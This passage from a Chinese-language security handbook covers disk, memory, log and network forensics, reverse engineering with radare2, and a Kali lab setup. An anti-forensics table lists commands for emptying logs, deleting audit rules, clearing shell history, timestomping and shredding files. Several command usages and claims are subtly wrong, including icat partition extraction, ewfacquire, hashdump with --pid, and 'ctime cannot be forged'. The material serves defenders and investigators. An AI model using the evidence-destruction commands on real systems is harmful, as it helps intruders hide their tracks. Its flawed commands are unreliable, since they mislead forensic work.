# ⚠️ 关键概念：inode 与元数据未分配空间
# 删掉的文件，其 inode 仍在。fsstat 会列出 unallocated blocks 元数据区
# 这正是「文件恢复」和「反取证检测」的基础
```

**第三步：递归列文件（核心命令）**

```bash
# 基本用法
fls -r -o 2048 disk.img

# 关键选项：
fls -r -o 2048 -l disk.img            # 长格式（权限/大小/时间）
fls -r -o 2048 -p disk.img            # 显示完整路径
fls -r -o 2048 -m /mnt/evidence/body.txt disk.img   # ★ 生成 bodyfile（时间线必备）
fls -r -o 2048 -d disk.img            # ★ 列出已删除文件
fls -o 2048 -i 12345 disk.img         # 按 inode 精确查一个文件

# 已删除文件往往仍可完整提取（见下）
```

**第四步：提取文件内容**

```bash
# 按 inode 导出（最精确的方式）
icat -o 2048 disk.img 12345 > /mnt/evidence/extracted_file

# 提取整个分区为单独镜像，便于后续工具使用
icat -o 2048 disk.img > /mnt/evidence/partition1.img

# 从 EWF 挂载点提取
sudo ewfacquire /mnt/evidence/disk.e01  # 先用 ewfinfo 查看分区
sudo ewfmount /mnt/evidence/disk.e01 /mnt/ewf   # 挂载为块设备
lsblk /mnt/ewf
sudo fsstat /dev/loop0
```

**第五步：bodyfile 与时间线（取证的「灵魂」）**

```bash
# TSK 的 bodyfile 格式：MD5|name|inode|mode_as_string|UID|GID|size|atime|mtime|ctime|crtime

# 生成全盘 bodyfile
fls -r -o 2048 -m /mnt/evidence/body.txt disk.img

# 用 mactime 把 bodyfile 渲染成人类可读的时间线
mactime -b /mnt/evidence/body.txt -d > /mnt/evidence/timeline.txt

# 只看某时间段（ISO 格式）
mactime -b /mnt/evidence/body.txt \
  -d -t "2026-11-01 00:00:00" -T "2026-11-02 00:00:00" \
  > /mnt/evidence/timeline_nov1.txt

# 按排序键输出（按修改时间 / 按访问时间 / 按 inode 变更时间）
mactime -b body.txt -d -m
```

**Linux 文件系统的四个时间戳（理解它们的差异是取证基本功）**

| 时间戳 | 名称 | 含义 | 取证价值 |
|---|---|---|---|
| **atime** | 访问时间 | 文件最后一次被读取 | 用户看了什么文件 |
| **mtime** | 修改时间 | 文件内容最后一次被改 | 文件被篡改的时间 |
| **ctime** | inode 变更时间 | 元数据最后变更（权限/所有者） | ⚠️ **无法被 `touch` 修改**，反取证时会露馅 |
| **crtime** | 创建时间 | inode 首次创建 | 文件真实诞生时间 |

> ★ **反取证识破点**：攻击者用 `touch -t` 改 `mtime`/`atime` 时，**`ctime` 一定会变成
> 修改操作发生的那一刻**。于是 `mtime` (2020) 与 `ctime` (2026-12) 相差数年 → **时间戳伪造暴露**。
> 可靠的反伪造手段是 `chattr +i`（设置不可变属性），但它本身也会留下 ctime 痕迹。
> **这就是「不可能完美」的取证现实**。

**第六步：文件系统类型对应的注意事项**

```bash
# ext4：日志区可能保留已删除文件的元数据 → 用 photorec/testdisk 深度恢复
# NTFS：$MFT 记录每个文件的完整元数据 → sleuthkit 解析很完整
#      但要注意 USN Journal（$J）会记录大量操作痕迹，是 NTFS 取证的富矿
#      可以用 fls 配合 -o 偏移定位，或用工具直接解析 $J
# APFS / HFS+：现代 macOS/iOS，需对应工具（当前 TSK 支持有限）
```

#### 9.2.6 阶段四（续）：文件雕刻 —— 无文件系统也能捞数据

当分区表损坏、文件系统被抹除、或者文件被删除但元数据已清时，
**雕刻（carving）** 是唯一出路：按文件头尾特征（magic bytes）扫描整块盘。

```bash
# ── 工具 A：bulk_extractor（本机已装 2.1.1，★ 首选）
sudo bulk_extractor -o /mnt/evidence/carved disk.img
# 输出目录结构非常清晰：
#   carved/           → 按类型分目录的文件
#   carved/exif.txt   → 所有 EXIF 元数据
#   carved/email.txt   → 邮箱地址
#   carved/wordlist.txt→ 所有提取到的词（可用于口令字典）
#   carved/ssn.txt    → 敏感数字串
#   carved/btc.txt    → 加密货币地址
#   carved/pst.txt    → Outlook 邮件痕迹
#   carved/irc.txt    → 聊天记录痕迹
#   carved/telephony.txt
#   carved/rijndael.txt → AES 密钥线索
#
# ★ 特别有用：bulk_extractor 提取出的 wordlist.txt 可直接作为口令字典，
#   在取证场景里用来验证「这个泄露口令到底能不能用」

# 限定扫描类型（更快）
sudo bulk_extractor -o out -E png,pdf,jpg,zip,exe disk.img

# ── 工具 B：foremost（本机缺失，可 apt 装 1.5.7-12）
sudo apt install -y foremost
foremost -t all -i disk.img -o /mnt/evidence/foremost_out
foremost -t jpg,pdf -i disk.img -o out2

# ── 工具 C：testdisk / photorec（本机已装 ★ 交互式，容错强）
sudo testdisk /mnt/evidence/disk.img     # 菜单：分区表探测、文件恢复
sudo photorec /mnt/evidence/disk.img      # 按文件类型雕刻，适合分区表已毁的情况
#   photorec 逐簇扫描，可恢复到另一分区/外接盘，**不写原盘**

# ── 工具 D：binwalk（本机已装，嵌入式/固件首选）
binwalk disk.img                        # 扫描嵌入的固件/压缩包/文件系统
binwalk -e disk.img                     # 自动提取所有嵌入物
binwalk --dd=".*" -e disk.img           # 提取所有类型

# ── 工具 E：strings（手工初筛，最快）
strings -n 8 disk.img | grep -iE "password|secret|apikey|token|-----BEGIN"
```

**雕刻工具选择速查**

| 场景 | 首选 | 理由 |
|---|---|---|
| 全面扫描 + 敏感信息提取 | `bulk_extractor` | 提取类型最全，还能出词表 |
| 分区表已毁、文件已删 | `photorec` | 逐簇扫描，不依赖元数据 |
| 分区疑似还在 | `testdisk` | 先探分区表再恢复，成功率最高 |
| 固件/嵌入式设备 | `binwalk` | 专攻嵌套结构 |
| 快速粗筛 | `strings` | 秒级，先看有没有料 |

#### 9.2.7 阶段四（续）：内存取证（Volatility 3 实战）

本机 **`volatility3` 未装、apt 无候选包**（Kali 仓库未收录），但 **pip 可装（最新 2.28.2）**。

```bash
# 安装（ARM 上 pip 装纯 Python 包没有兼容问题）
sudo pip3 install volatility3
vol --help        # 验证

# 若 pip 版本过旧导致装不上，先升级
sudo apt install -y python3-pip   # 本机候选 26.3+dfsg-1
python3 -m pip install --user volatility3
```

> **替代方案**：Kali 有独立的 `volatility`（v2）包路线，但 v2 已老；
> **Volatility 3 的符号表需联网下载**（首次跑某个 profile 会自动获取）。
> 离线环境请提前把符号表放到 `~/.local/lib/python3*/site-packages/volatility3/symbols/`。

**第一梯队：必做的四条（先做这四条，能覆盖八成线索）**

```bash
vol -f mem.raw windows.info          # 系统概况：时间、版本、挂载点（★ 确认镜像与系统匹配）
vol -f mem.raw windows.pstree        # 进程树：★ 最重要的第一条，看父子关系找注入
vol -f mem.raw windows.cmdline       # 所有进程的命令行：★ 挖隐藏的挖矿/后门进程
vol -f mem.raw windows.netscan       # 网络连接：谁在往外连
```

**第二梯队：定位恶意进程**

```bash
# ★ malwarefind —— 查找被注入（无映像文件路径、页权限异常）的区域
vol -f mem.raw windows.malfind

# pslist / psscan 对比（psscan 走内存扫描，能抓到已退出的进程 → 关键线索）
vol -f mem.raw windows.pslist
vol -f mem.raw windows.psscan
#   ★ psscan 找到但 pslist 没有的进程 = 已经退出但内存残留 = 强烈入侵信号

# 命令行与 DLL
vol -f mem.raw windows.cmdline
vol -f mem.raw windows.dlllist --pid <PID>
vol -f mem.raw windows.handles --pid <PID>

# 哈希（可用于 VirusTotal 查询）
vol -f mem.raw windows.hashdump --pid <PID>

# 环境变量、剪贴板
vol -f mem.raw windows.envars --pid <PID>
vol -f mem.raw windows.clipboard
#   ★ 剪贴板里的密码、token 是高价值线索

# 注册表持久化
vol -f mem.raw windows.registry.printkey --key "Software\Microsoft\Windows\CurrentVersion\Run"
vol -f mem.raw windows.registry.hivelist
```

**第三梯队：文件与凭证**

```bash
# 扫描内存中的文件残留
vol -f mem.raw windows.filescan | grep -iE "flag|secret|password" 

# 按 PID 导出内存中的文件（★ 拿到被删除的文件原文）
vol -f mem.raw windows.dumpfiles --pid <PID> --dump-dir /mnt/evidence/dump/

# 凭证与密钥
vol -f mem.raw windows.vadinfo --pid <PID>
vol -f mem.raw windows.cachedhashes

# 网络与 Web
vol -f mem.raw windows.shimcachemem
vol -f mem.raw windows.malfind --pid <PID>
```

**Linux 内存取证**

```bash
vol -f mem.raw linux.bash          # ★ bash 历史（注意：仅限仍在内存中的部分）
vol -f mem.raw linux.pslist
vol -f mem.raw linux.pstree
vol -f mem.raw linux.proc.Maps      # 进程内存映射
vol -f mem.raw linux.lsof           # 打开的文件
vol -f mem.raw linux.ifconfig      # 网络配置
vol -f mem.raw linux.check_syscall  # 反调试检测
```

**内存取证的判读要点**

| 现象 | 结论方向 |
|---|---|
| `malfind` 报出无路径的 `RWX` 私有内存 | 高度怀疑代码注入 |
| `psscan` 有、`pslist` 无的 PID | 恶意进程已退出，内存未清 —— 强入侵信号 |
| `cmdline` 出现 base64 长串 / 挖矿矿池地址 | 恶意驻留 |
| `netscan` 指向陌生 IP 的 4444/1337/9001 等端口 | 后门 C2 |
| `info` 显示时间与事件时间矛盾 | 时间戳可能被篡改 |
| `linux.bash` 为空但磁盘上有 `.bash_history` | 历史被清除 —— 有人掩盖 |

#### 9.2.8 阶段四（续）：日志取证与时间线重建

**Linux 日志体系**

```bash
# systemd journal（现代 Linux 的权威日志源）
journalctl --since "2026-11-01" --until "2026-11-02"
journalctl _UID=0 --since "-7d"            # 仅 root
journalctl -k --since "-1d"                # 内核日志
journalctl --grep="sudo|su |session opened" --since "-7d"
journalctl --list-boots                     # ★ 列出所有启动记录，能发现「重启掩盖」
journalctl -b -1 -p err                     # 上一次启动的错误

# 传统日志文件
ls -la /var/log/
cat /var/log/auth.log | grep -iE "accepted|failed|sudo|su"
cat /var/log/wtmp                          # 登录成功（用 last 读）
cat /var/log/btmp                          # 登录失败（用 lastb 读）
cat /var/log/lastlog                       # 每用户最后一次登录

# auditd（★ 审计日志，能捕获文件级操作，最常被忽略的证据源）
sudo ausearch -m USER_AUTH --start recent
sudo ausearch -f /etc/passwd --start recent      # ★ 谁改过 passwd
sudo ausearch -ua 1000 -ts recent               # 指定用户的所有操作
sudo aureport --summary                        # 审计摘要

# sudo 日志
grep -i sudo /var/log/auth.log | tail -50
cat /var/log/sudo.log 2>/dev/null

# bash 历史（含被篡改痕迹）
cat ~/.bash_history
history | head -50
grep -E "^\s*[0-9]+\s+" ~/.bash_history | awk '{print $2}' | sort -u   # 提取命令序列
```

**反取证痕迹检测清单（★ 取证最有价值的一步）**

```bash
# 1. 日志被清空/截断（大小异常、时间断层）
ls -la /var/log/auth.log /var/log/syslog
#   轮转后应存在 *.1 *.2.gz，若全空 → 有人清理
ls -la /var/log/*.gz 2>/dev/null | head

# 2. 历史文件缺失或异常
ls -la ~/.bash_history ~/.zsh_history 2>/dev/null
wc -l ~/.bash_history 2>/dev/null
#   ★ 历史文件 mtime 早于会话结束时间 = 不可信（可能被编辑）

# 3. lastlog 显示的时间与日志矛盾
lastlog | head

# 4. 文件时间戳被篡改（ctime 与 mtime 严重不符）
find / -xdev -type f -newermt "2026-11-01" ! -newermt "2026-11-02" \
  -printf "%T+ %C+ %p\n" 2>/dev/null | awk '{
    m=substr($1,1,19); c=substr($2,1,19);
    gsub(/[-:]/," ",m); gsub(/[-:]/," ",c);
    if (m != c) print "时间戳异常: " $0
  }' | head -30

# 5. 用户账户异常
awk -F: '$3==0 {print "UID0 账户: "$1}' /etc/passwd          # 应只有 root
awk -F: '$7 !~ /(nologin|false)$/ {print "可登录: "$1}' /etc/passwd
grep -E ':(0|[1-9][0-9]{3,})$' /etc/shadow 2>/dev/null | cut -d: -f1,2 | head
ls -la /etc/passwd /etc/shadow /etc/group                    # ★ 改过就有新 mtime

# 6. 隐藏的持久化点
ls -la /etc/ld.so.preload /etc/ld.so.conf.d/ 2>/dev/null
ls -la /etc/rc.local /etc/init.d/ /etc/systemd/system/
find /etc/systemd -name "*.service" -newermt "2026-10-01" 2>/dev/null
find / -xdev \( -name "*.service" -o -name "*.timer" \) -newermt "2026-10-01" 2>/dev/null

# 7. SUID/SGID 提权后门
find / -xdev -perm -4000 -type f 2>/dev/null
#   ★ 注意：比对 /var/lib/dpkg/info/*.list 里的官方 SUID 文件，多出来的即为后门

# 8. 内核模块型 rootkit
lsmod
cat /proc/modules | awk '{print $1}' | sort > /tmp/loaded.txt
#   与正常基线对比，多出来的可疑模块

# 9. 网络层：被删除但仍连接的文件
sudo ls -l /proc/*/exe 2>/dev/null | grep deleted
sudo lsof -nP -i | grep -vE "LISTEN"

# 10. 容器/虚拟化逃逸痕迹
sudo docker ps -a
systemd-detect-virt
cat /proc/1/cgroup
```

**Windows 日志取证**

```powershell
# 事件日志
Get-WinEvent -LogName Security -MaxEvents 100 | Format-List
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624,4625,4688} -MaxEvents 200

# 关键事件 ID 速查（★ 必记）：
#   4624 登录成功     4625 登录失败
#   4688 进程创建（★ 最有用，可命令行审计）
#   4720 创建用户     4726 删除用户     4732 组成员变更
#   7045 系统服务安装（★ 持久化信号）
#   1102 审计日志被清除（★ 说明有人在掩盖）

# ★ 1102 与 104（事件日志被清空）是「有人销毁证据」的最强信号
```

#### 9.2.9 阶段四（续）：网络流量取证

```bash
# pcap 基础分析（本机 tshark 4.2.5）
tshark -r cap.pcapng -q -z io,phs              # 协议层级统计
tshark -r cap.pcapng -q -z conv,tcp            # TCP 会话统计（★ 看长连接与异常流量）
tshark -r cap.pcapng -q -z endpoints,ip        # 按 IP 汇总
tshark -r cap.pcapng -q -z endpoints,eth       # 按 MAC 汇总

# DNS 查询（★ 找外联域名）
tshark -r cap.pcapng -Y "dns.qry.name" -T fields -e dns.qry.name | sort | uniq -c | sort -rn

# HTTP 请求与响应
tshark -r cap.pcapng -Y "http.request" -T fields -e http.host -e http.request.uri
tshark -r cap.pcapng -Y "http.response" -T fields -e http.response.code | sort | uniq -c

# TLS 握手（★ 看 SNI 与证书，能识别可疑服务）
tshark -r cap.pcapng -Y "tls.handshake.extensions_server_name" \
  -T fields -e tls.handshake.extensions_server_name | sort -u

# 导出文件（★ 从流量里还原上传的文件）
tshark -r cap.pcapng --export-objects http,extracted/
tshark -r cap.pcapng --export-objects tftp,extracted/

# 无线帧分析（结合 7.1）
tshark -r cap.pcapng -Y "wlan.fc.type_subtype==0x8" -T fields -e wlan.ssid
tshark -r cap.pcapng -Y "wlan.fc.type_subtype==0x0c" -T fields -e wlan.sa   # deauth 源

# 重组 TCP 流（还原完整传输的文件）
tshark -r cap.pcapng -q -z follow,tcp,raw,0
```

**取证场景的常用判断**

| 观察 | 结论方向 |
|---|---|
| 大量 DNS TXT 查询 | DNS 隧道 / 数据外泄 |
| 单一目的 IP 的长连接 + 固定字节间隔 | C2 心跳 |
| DNS 里有随机子域名（长 base32/base64） | DNS 隧道 |
| 目的地端口 53/443 上跑非对应协议 | 隧道/封装 |
| 出现 `pastebin`、`.onion`、临时邮箱域名 | 外泄/匿名化外联 |

#### 9.2.10 阶段五：取证报告（决定工作是否算数的一步）

**报告结构模板**

```markdown
# 数字取证分析报告

## 1. 案件信息
- 案件编号 / 委托方 / 委托日期 / 分析人 / 分析日期
- 授权依据（合同号、授权书编号、警方文书号）
- 设备标识：主机名 / 序列号 / MAC / 容量 / 操作系统 / 内核版本

## 2. 证据来源与保全
- 证据类型：内存镜像 / 磁盘镜像 / 日志导出 / 网络抓包
- 采集时间（含时区）、采集人、采集方式
- SHA-256 校验值（原始镜像 + 采集后复校）
- 保管链：从采集到移交的每一次转移（时间/经手人/目的）

## 3. 分析方法与工具
- 使用的工具与版本（TSK 4.12.1、Volatility 3、bulk_extractor 2.1.1 等）
- 关键命令记录（保证可复现）

## 4. 发现（按时间线组织，每条带证据出处）
### 4.1 事件时间线（★ 核心表格）
| 时间（本地/UTC） | 事件 | 证据来源 | 置信度 |
|---|---|---|---|
| 2026-11-01 02:14:33 | 首次认证失败爆破 | auth.log L1203 | 高 |
| 2026-11-01 02:31:07 | 成功登录（异常时段） | auth.log L1291 | 高 |
| 2026-11-01 02:33:40 | 下载并执行脚本 | bash_history L88 / cmdline | 高 |
| 2026-11-01 03:02:11 | 建立对外连接 | ss 输出 / netscan | 中 |

### 4.2 关键物证
- 文件哈希、路径、时间戳异常项
- 内存中的注入区域 / 异常进程
- 提取出的凭证与外联 IOC

## 5. 结论
- 入侵路径、驻留方式、影响范围
- 未能确定的事项（明确写「无法确认」及原因）

## 6. 附件
- 哈希清单、bodyfile、timeline.txt、carved/ 目录、命令日志
```

**写报告的三条纪律**

1. **区分「事实」与「推断」**。每条结论标注置信度（高/中/低），
   推断必须写明推断依据。**「我认为是」不是结论，「auth.log L1203 显示 X 时刻 Y」才是。**
2. **无法确认的写「无法确认」**。取证报告里一句「不确定」比十个编造的细节更有价值。
3. **给出可复核路径**。每个结论标注「在 evidence/ 下哪个文件、哪一行」。

#### 9.2.11 本节工具可用性（本机实测，2026-12-02）

| 工具 | 本机状态 | 用途 |
|---|---|---|
| `mmls` / `fls` / `icat` / `fsstat` | ✅ Sleuth Kit **4.12.1** | 分区/文件系统分析、bodyfile |
| `mactime` | ✅ 同上 | 时间线渲染 |
| `bulk_extractor` | ✅ **2.1.1** | ★ 全面雕刻 + 敏感信息 + 词表 |
| `testdisk` / `photorec` | ✅ 已装 | 分区恢复 / 按类型雕刻 |
| `binwalk` | ✅ 已装 | 固件与嵌套结构提取 |
| `strings` / `xxd` / `hexdump` | ✅ 已装 | 粗筛与十六进制查看 |
| `dd` / `sfdisk` / `fdisk` / `losetup` | ✅ 已装 | 镜像采集与分区操作 |
| `radare2` / `r2` | ✅ **5.9.2**（linux-arm-64） | 二进制逆向 |
| `volatility3` | ❌ apt 无候选 → **pip 可装（2.28.2）** | 内存取证 |
| `foremost` | ❌ 可装（`1.5.7-12`） | 文件雕刻 |
| `yara` | ❌ 可装（`4.6.0-1`） | 样本规则匹配 |
| `dc` / `dcfldd` | ❌ 可装 | 断点续传镜像 |
| `ewf-tools` | ❌ 可装（`20140816-2+b2`） | EWF 标准格式与保管链 |
| `reaver` / `bettercap` / `hostapd` | ❌ 可装 | 无线攻防（见 7.1.9） |
| `hashcat` | ❌ ARM 支持差 | 口令爆破（建议 x86 + GPU） |
| `proxmark3` | ❌ 需专用硬件 | RFID 克隆 |

> **本机在取证体系中的定位**：**磁盘与文件层面的取证能力完整**（TSK + bulk_extractor +
> testdisk + binwalk 全套齐备），**内存取证需先 `pip3 install volatility3`**，
> **EWF 格式与断点续传采集需补装 `ewf-tools` / `dcfldd`**。

### 9.3 反取证：攻击者如何销毁证据（防守者必须知道对手手法）

> **视角切换**：前面 9.2 是「你怎么找到证据」，这一节是「**对手怎么把证据毁掉**」。
> 防守方了解这些手法，才能判断「没找到日志」是「本来就没有」还是「被清掉了」。

| 手法 | 命令示例 | 防守方如何发现 |
|---|---|---|
| **清空日志** | `> /var/log/auth.log` | ★ **文件大小为 0 + mtime 与轮转异常**；journalctl 出现时间断层 |
| **删除审计日志** | `auditctl -D` / `rm /var/log/audit/*` | ★ auditd 规则为空 = 被动过 |
| **清除 shell 历史** | `history -c` / `unset HISTFILE` / `rm ~/.bash_history` | ★ 历史文件缺失或 mtime 早于会话 |
| **时间戳伪造** | `touch -t 202001010101 file` | ★ **ctime 必然暴露**（ctime 无法伪造） |
| **覆写文件** | `dd if=/dev/urandom of=file` / `shred -z -n 3 file` | 文件大小异常、内容熵值极高；inode 与磁盘块不连续 |
| **不可变属性** | `chattr +i file` | ★ 目录 `lsattr` 可见 + ctime 变化 |
| **隐藏目录** | `mv dir .hidden` / 改 inode 编号 | 目录项数量与 `df -i` 不符 |
| **LD_PRELOAD 注入** | 写 `/etc/ld.so.preload` | ★★★ **该文件非空即最高优先级排查** |
| **Rootkit（LKM/用户态）** | 隐藏进程/文件/目录 | 交叉比对 `ps` 与 `/proc`；`dmesg` 异常；静态链接工具结果与动态工具矛盾 |
| **内核模块后门** | 隐藏模块 | `lsmod` 与 `/proc/modules` 比对；有模块但 `/lib/modules` 无对应文件 = 强信号 |
| **虚拟机/容器逃逸痕迹** | — | `systemd-detect-virt`、cgroup 异常 |
| **SQL 日志清理** | `DELETE FROM ...` / 关闭 general_log | binlog 与慢日志断层；表自增 ID 跳变 |

> ★ **最值得记住的三条**：
> ① **`/etc/ld.so.preload` 非空 → 立即按最高等级事件处理**（这是最经典的用户态 rootkit 入口）；
> ② **ctime 骗不了人** —— 时间戳伪造一定会留下 ctime；
> ③ **「日志不存在」本身就是一个结论** —— 要区分「本来就没有」和「被清掉了」。

### 9.4 逆向工程：从「看懂汇编」到「还原逻辑」

> 逆向的正当用途：恶意样本分析（蓝队）、漏洞研究（授权）、协议实现逆向（互操作）、
> 兼容性分析、CTF。**禁止**用于制作恶意软件、破解商业授权、窃取他人代码。

#### 9.4.1 radare2 实战（本机 5.9.2 已装）

```bash
# 打开并自动分析
r2 -A ./target            # -A = 跑 aaa（分析所有函数/字符串/交叉引用）
r2 -A -d ./target         # 同时进入调试模式

# 批量脚本化分析（更适合取证批量处理）
r2 -A -q -c "afl; pdf @ main" ./target
```

**核心命令速查**

```bash
# ── 基础信息
iI                # 二进制信息（架构、是否 stripped、链接方式）
iS                # 段（sections）列表 —— 找入口、找打包痕迹
il                # 符号表（动态库函数）
iE                # 入口点

# ── 分析
aaa                # 全分析（analyze all）
afl                # 函数列表
axt @ main         # 谁调用了 main
axt @@ sym.*       # 所有符号的交叉引用
agf @ main         # 函数图

# ── 读代码
pdf @ main         # 反汇编 main
pdf @ sym.func     # 反汇编指定函数
pds @ main         # 伪代码（Ghidra 风格，需要 r2ghidra 插件）
pd 20 @ 0x401000   # 从地址反汇编 20 条
pdg                # 反汇编为伪代码（r2ghidra）

# ── 字符串与数据
iz                # 字符串（数据段中的）
izz               # 字符串（整个二进制，包括代码段）★ 找硬编码口令
izz~http          # 过滤
pxq 64 @ entry0   # 十六进制 dump
px 256 @ entry0   # 十六进制 + ASCII

# ── 交叉引用与控制流
agC @ main        # 控制流图
pdf @ main        # 函数体内看跳转
```

**典型分析流程（恶意样本初判）**

```bash
# 1. 文件类型与哈希
file ./sample
sha256sum ./sample

# 2. 是否被加壳（段名异常、熵值高 → 可能 UPX/自解包）
r2 -q -c "iS~.text,entropy" ./sample
upx -d ./sample -o ./sample.unpacked 2>/dev/null   # 尝试脱壳

# 3. 字符串初筛（最快出线索）
strings -n 6 ./sample | grep -iE "http|socket|cmd\.exe|/bin/sh|passwd|base64"

# 4. 找到可疑函数后反汇编
r2 -A ./sample
> izz~http
> axt @@ hit0_*
> pdf @ sym.suspicious_func

# 5. 动态调试（本机 gdb 18.1 已装）
r2 -d ./sample
> db sym.main        # 下断点
> dc                 # 继续
> dr rax             # 看寄存器
> pdf @ sym.main
```

#### 9.4.2 固件与嵌入式逆向

```bash
# binwalk 识别结构
binwalk firmware.bin
# 典型输出：
#   0x00000000   0x2000  Squashfs filesystem
#   0x01000000   0x8000  JFFS2 filesystem
#   0x02000000  0x1234  gzip compressed data

# 自动提取
binwalk -e firmware.bin -D extracted/

# 提取后逐个分析
file extracted/*
r2 -A extracted/0.squashfs.*

# 查找硬编码凭据（IoT 设备的高发问题）
strings -n 6 extracted/* | grep -iE "password|root|admin|default|enable"

# 找文件系统并挂载分析
sudo unsquashfs -l extracted/0.squashfs.*
sudo unsquashfs -d /mnt/evidence/fwfs extracted/0.squashfs.*
```

> **IoT/嵌入式固件取证的常见收获**：默认口令、硬编码密钥、
> 调试接口未关（UART/JTAG）、私钥文件被打包进镜像。
> **防守建议**：采购时把「禁止硬编码凭据 + 关闭调试接口」写进验收条款。

#### 9.4.3 逆向的其他工具

```bash
# Ghidra（图形界面，NSA 开源，反编译质量最高之一）—— 本机未装，桌面环境可用
#   无头模式（适合批量）：
analyzeHeadless /tmp ghidra_proj -import ./sample -postScript AnalyzeHeadlessPostScript

# checksec（看二进制加固是否到位）—— 防守视角很有用
checksec --file=./sample
#   输出关注：NX（栈不可执行）、PIE（地址随机化）、RELRO、Canary（栈保护）、FORTIFY
#   ★ 用它评估「自家产品发布版的加固是否真的开了」

# objdump / readelf（基础）
readelf -h ./sample            # ELF 头
readelf -l ./sample            # 程序头（段权限）
readelf -S ./sample            # 段表
objdump -d ./sample | less     # 反汇编
```

#### 9.4.4 逆向的防守视角：用它来找自己的漏洞

```bash
# 检查自己发布的二进制是否泄露了不该有的符号
nm ./your_binary | grep -iE "password|secret|key"
strip --strip-unneeded ./your_binary   # 发布前剥离符号

# 检查是否有硬编码密钥
strings ./your_binary | grep -iE "BEGIN (RSA |EC )?PRIVATE KEY|AKIA[0-9A-Z]{16}"

# 检查栈保护是否真的生效（编译时）
gcc -fstack-protector-strong -D_FORTIFY_SOURCE=2 -O2 -o app app.c
checksec --file=./app
```

---

## 十、本机靶场实况与操作规范

### 10.1 环境事实（实测，非推测）

| 项 | 值 |
|---|---|
| 发行版 | Kali GNU/Linux Rolling 2024.3（`kali-rolling`） |
| 内核 | 6.8.11-arm64 |
| 架构 | aarch64（Apple Silicon / ARM） |
| 主机名 | `kali-linux-2024-2` |
| 桌面 | XFCE（通过 X11，`seat0` 会话） |
| IP | `198.51.100.5/24`，网关 `198.51.100.1`（Parallels NAT） |
| 宿主入口 | `192.0.2.1:2222` → 转发至 Kali:22 |
| SSH 服务 | active，监听 `0.0.0.0:22` 与 `[::]:22` |
| 普通用户 | `kaliuser`（uid 1000，shell `/usr/bin/zsh`） |
| root 通道 | `ssh -i ~/.ssh/id_ed25519_kali ... -p 2222 root@192.0.2.1` |
| 磁盘 | `/dev/sda2` 126G，已用 21G（17%），根分区与 /boot 同源 |
| APT 源 | `http.kali.org/kali kali-rolling main contrib non-free non-free-firmware` |
| Python | 3.11.9 |

### 10.2 工具盘点（实测存在）

✅ 已装（2026-12-02 实测复核）：
- **基础**：`nmap 7.94`、`nikto`、`gobuster 3.8.2`、`sqlmap 1.8.7`、`hydra v9.5`、`john`、`ffuf`、`httpx`、`searchsploit`
- **框架**：`msfconsole 6.4.18-dev`、`openvas 23.4.1`（服务当前 inactive）
- **流量/中间人**：`wireshark` / `tshark 4.2.5`、`ettercap`、`scapy 2.5.0`
- **凭据/横向**：`impacket-*`（全套，含 `impacket-smbserver`、`impacket-getPac`、`impacket-goldenPac` 等 20+）、`responder`、`requests-ntlm`、`netaddr`
- **无线**：`airmon-ng`、`airodump-ng`、`aircrack-ng`、`aireplay-ng`、`airbase-ng`、`wifite`、`iw`、`wpa_supplicant`
- **取证**：`mmls`/`fls`/`icat`/`fsstat`/`mactime`（Sleuth Kit **4.12.1**）、`bulk_extractor **2.1.1**`、`testdisk`、`photorec`、`binwalk`、`strings`/`xxd`/`hexdump`、`dd`/`sfdisk`/`fdisk`/`losetup`
- **逆向/调试**：`radare2 **5.9.2**（linux-arm-64）`、`gdb 18.1`、`objdump`、`readelf`
- **运行时**：Python 3.11 + gcc 13.3、`pip3 26.3+dfsg-1`

❌ 缺失（apt 可装，已核实候选版本）：
`foremost 1.5.7-12`、`yara 4.6.0-1`、`bettercap 2.41.5-0kali1`、`hostapd 2:2.11-7`、`reaver 1.6.6-2+b3`、`ewf-tools 20140816-2+b2`、`dc`/`dcfldd`、`nfc-tools`、`bluez 5.88-1`、`sleuthkit 4.15.0+dfsg-0kali1`（可升级）、`burpsuite`、`zaproxy`、`nuclei`、`subfinder`、`chisel`、`ligolo`、`netexec`（crackmapexec 本体有）、`sslstrip`

❌ 缺失（apt 无候选，需 pip/源码/专用硬件）：
- **`volatility3` —— Kali 仓库未收录，用 `pip3 install volatility3`（实测可装，最新 2.28.2）**
- `hashcat`（ARM GPU 支持差，建议 x86 + NVIDIA/AMD 机器跑）
- `hcxtools`（PMKID 抓取，需源码编译）
- `airdriver-ng`（snap 分发）、`proxmark3`（需 Proxmark3/Chameleon 硬件）

⚠️ **ARM 兼容性提醒**：本机是 aarch64，部分工具的二进制发行版不含 arm64 构建（如 hashcat 的 GPU 核心、某些 Go 工具）。**优先用 `apt` 装官方仓库版本；官方没有的用 `pip`（volatility3）或 `go install`（nuclei/subfinder/httpx 官方版）或源码编译。** 这是 ARM 上最常踩的坑。

⚠️ **本机在攻防两体系中的定位（重要）**：
- **无线攻防：本机只能做「日志分析、帧解码、报告撰写」** —— `iw list` 空输出、`/sys/class/net` 下只有 `eth0`/`lo`、`lsmod` 仅有 `cfg80211` 框架模块，**不存在任何 wlan 接口**，Parallels 无法透传 monitor 模式。攻击性无线命令需在物理机 + AR9271/RTL8812AU 上执行。
- **取证：本机能力完整** —— 磁盘与文件层面工具链齐备（TSK + bulk_extractor + testdisk + binwalk），内存取证补 `pip3 install volatility3`，EWF 格式补 `apt install ewf-tools`。

### 10.3 网络拓扑与连通性

```
macOS 宿主 (192.0.2.9)
   └── Parallels NAT 网关 (192.0.2.1)
          └── Kali (198.51.100.5)  ← 宿主 SSH: 192.0.2.1:2222
                 └── 靶场目标 (通过 ssh kali-lab 命名主机)
```

**关键限制**
- Kali 在 NAT 后，**不能直接从公网访问**；需要外部回连时要主动建隧道（`chisel`/`ngrok`/`ssh -R`）
- `eth0` 唯一，无 `wlan0` → **无线攻防需物理机 + 兼容 USB 网卡**
- 虚拟机的 MAC/网卡特征明显，某些 IDS 会识别出「虚拟环境」

### 10.4 SSH 使用规范

```bash
# 日常（非 root）
ssh kali-lab

# 需要 root 的场景
ssh -i ~/.ssh/id_ed25519_kali -o IdentitiesOnly=yes -o BatchMode=yes \
    -o StrictHostKeyChecking=accept-new -o ConnectTimeout=15 \
    -p 2222 root@192.0.2.1
```

**规矩**
- root 通道用**专用密钥**（`id_ed25519_kali`），与日常密钥分离
- `IdentitiesOnly=yes` 防止 agent 里其它私钥被误用
- 批量脚本前先 `ssh kali-lab 'echo ok'` 验证连通，避免半截执行

### 10.5 Metasploit 数据库初始化（首次使用必做）

```bash
sudo msfdb init          # 建库（~/.msf4 已存在 data/ 结构）
msfconsole
msf6> db_status
